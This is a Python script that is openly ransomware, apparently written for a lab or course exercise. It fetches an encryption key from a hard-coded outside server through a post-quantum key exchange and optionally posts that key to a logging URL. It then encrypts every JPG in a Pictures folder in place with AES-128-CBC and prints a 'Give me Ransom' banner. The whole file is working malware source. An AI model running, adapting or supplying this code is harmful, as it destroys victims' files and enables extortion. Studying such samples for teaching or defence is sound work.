#!/usr/bin/env python3
import base64
import binascii
import glob
import json
import os
import subprocess
import sys
import urllib.error
import urllib.request

KEM_BASE = os.environ.get("CSC_KEM_BASE", "http://140.113.207.249:8080")
LOG_URL = os.environ.get("CSC_LOG_URL", "")


def http_json(url: str, data: bytes | None = None, headers: dict | None = None) -> dict:
    req = urllib.request.Request(url, data=data, headers=headers or {}, method="GET" if data is None else "POST")
    with urllib.request.urlopen(req, timeout=30) as resp:
        return json.loads(resp.read().decode("utf-8"))


def kem_fetch_key_iv() -> tuple[bytes, bytes]:
    pk_url = KEM_BASE.rstrip("/") + "/kem/public-key"
    j0 = http_json(pk_url)
    session_id = j0["session_id"]
    pk_b64 = j0["public_key"]
    pk = base64.b64decode(pk_b64)

    try:
        from kyber_py.kyber import Kyber512

        shared, ct = Kyber512.encaps(pk)
    except Exception:
        from kyber_py.ml_kem import ML_KEM_512

        shared, ct = ML_KEM_512.encaps(pk)

    dec_url = KEM_BASE.rstrip("/") + "/kem/decapsulate"
    body = json.dumps(
        {
            "session_id": session_id,
            "ciphertext": base64.b64encode(ct).decode("ascii"),
        }
    ).encode("utf-8")
    j1 = http_json(
        dec_url,
        data=body,
        headers={"Content-Type": "application/json"},
    )
    key_hex = j1["key"]
    iv_hex = j1["iv"]
    key = binascii.unhexlify(key_hex)
    iv = binascii.unhexlify(iv_hex)
    if len(iv) < 16:
        iv = (iv + b"\x00" * 16)[:16]
    if len(iv) > 16:
        iv = iv[:16]
    if len(key) < 16:
        key = (key + b"\x00" * 16)[:16]
    if len(key) > 16:
        key = key[:16]
    return key, iv


def log_key_iv(key_hex: str, iv_hex: str) -> None:
    line = f"KEY_SERVER_LOG key={key_hex} iv={iv_hex}"
    print(line, flush=True)
    if LOG_URL:
        try:
            payload = json.dumps({"key": key_hex, "iv": iv_hex}).encode("utf-8")
            req = urllib.request.Request(
                LOG_URL,
                data=payload,
                headers={"Content-Type": "application/json"},
                method="POST",
            )
            urllib.request.urlopen(req, timeout=10).read()
        except urllib.error.URLError as e:
            print(f"[ransomware] log post failed: {e}", file=sys.stderr, flush=True)


def encrypt_jpgs(key: bytes, iv: bytes) -> None:
    key_h = binascii.hexlify(key).decode("ascii")
    iv_h = binascii.hexlify(iv).decode("ascii")
    pics = "/app/Pictures"
    for path in sorted(glob.glob(os.path.join(pics, "*.jpg"))):
        tmp = path + ".tmp"
        subprocess.check_call(
            [
                "openssl",
                "enc",
                "-aes-128-cbc",
                "-K",
                key_h,
                "-iv",
                iv_h,
                "-in",
                path,
                "-out",
                tmp,
            ]
        )
        os.replace(tmp, path)


BANNER = r"""
                                                            ;i.
                                                             M$L                    .;i.
                                                             M$Y;                .;iii;;.
                                                            ;$YY$i._           .iiii;;;;;
                                                           .iiiYYYYYYiiiii;;;;i;iii;; ;;;
    _____ _                                               .;iYYYYYYiiiiiiYYYiiiiiii;;  ;;;
   / ____(_)                                           .YYYY$$$$YYYYYYYYYYYYYYYYiii;; ;;;;
  | |  __ ___   _____   _ __ ___   ___               .YYY$$$$$$YYYYYY$$$$iiiY$$$$$$$ii;;;;
  | | |_ | \ \ / / _ \ | '_ ` _ \ / _ \             :YYYF`,  TYYYYY$$$$$YYYYYYYi$$$$$iiiii;
  | |__| | |\ V /  __/ | | | | | |  __/             Y$MM: \  :YYYY$$P"````"T$YYMMMMMMMMiiYY.
   \_____|_| \_/ \___| |_| |_| |_|\___|          `.;$$M$$b.,dYY$$Yi; .(     .YYMMM$$$MMMMYY
  |  __ \                                      .._$MMMMM$!YYYYYYYYYi;.`"  .;iiMMM$MMMMMMMYY
  | |__) |__ _ _ __  ___  ___  _ __ ___         ._$MMMP` ```""4$$$$$iiiiiiii$MMMMMMMMMMMMMY;
  |  _  // _` | '_ \/ __|/ _ \| '_ ` _ \         MMMM$:       :$$$$$$$MMMMMMMMMMM$$MMMMMMMYYL
  | | \ \ (_| | | | \__ \ (_) | | | | | |      :MMMM$$.    .;PPb$$$$MMMMMMMMMM$$$$MMMMMMiYYU:
  |_|  \_\__,_|_| |_|___/\___/|_| |_| |_|       iMM$$;;: ;;;;i$$$$$$$MMMMM$$$$MMMMMMMMMMYYYYY
                                                 `$$$$i .. ``:iiii!*\`.$$$$$$$$$MMMMMMM$YiYYY
                                                 :Y$$iii;;;.. ` ..;;i$$$$$$$$$MMMMMM$$YYYYiYY:
                                                  :$$$$$iiiiiii$$$$$$$$$$$MMMMMMMMMMYYYYiiYYYY.
                                                   `$$$$$$$$$$$$$$$$$$$$MMMMMMMM$YYYYYiiiYYYYYY
                                                    YY$$$$$$$$$$$$$$$$MMMMMMM$$YYYiiiiiiYYYYYYY
                                                   :YYYYYY$$$$$$$$$$$$$$$$$$YYYYYYYiiiiYYYYYYi'
"""


def show_banner() -> None:
    print(BANNER, end="", flush=True)


def main() -> int:
    key, iv = kem_fetch_key_iv()
    key_hex = binascii.hexlify(key).decode("ascii")
    iv_hex = binascii.hexlify(iv).decode("ascii")
    log_key_iv(key_hex, iv_hex)
    encrypt_jpgs(key, iv)
    show_banner()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
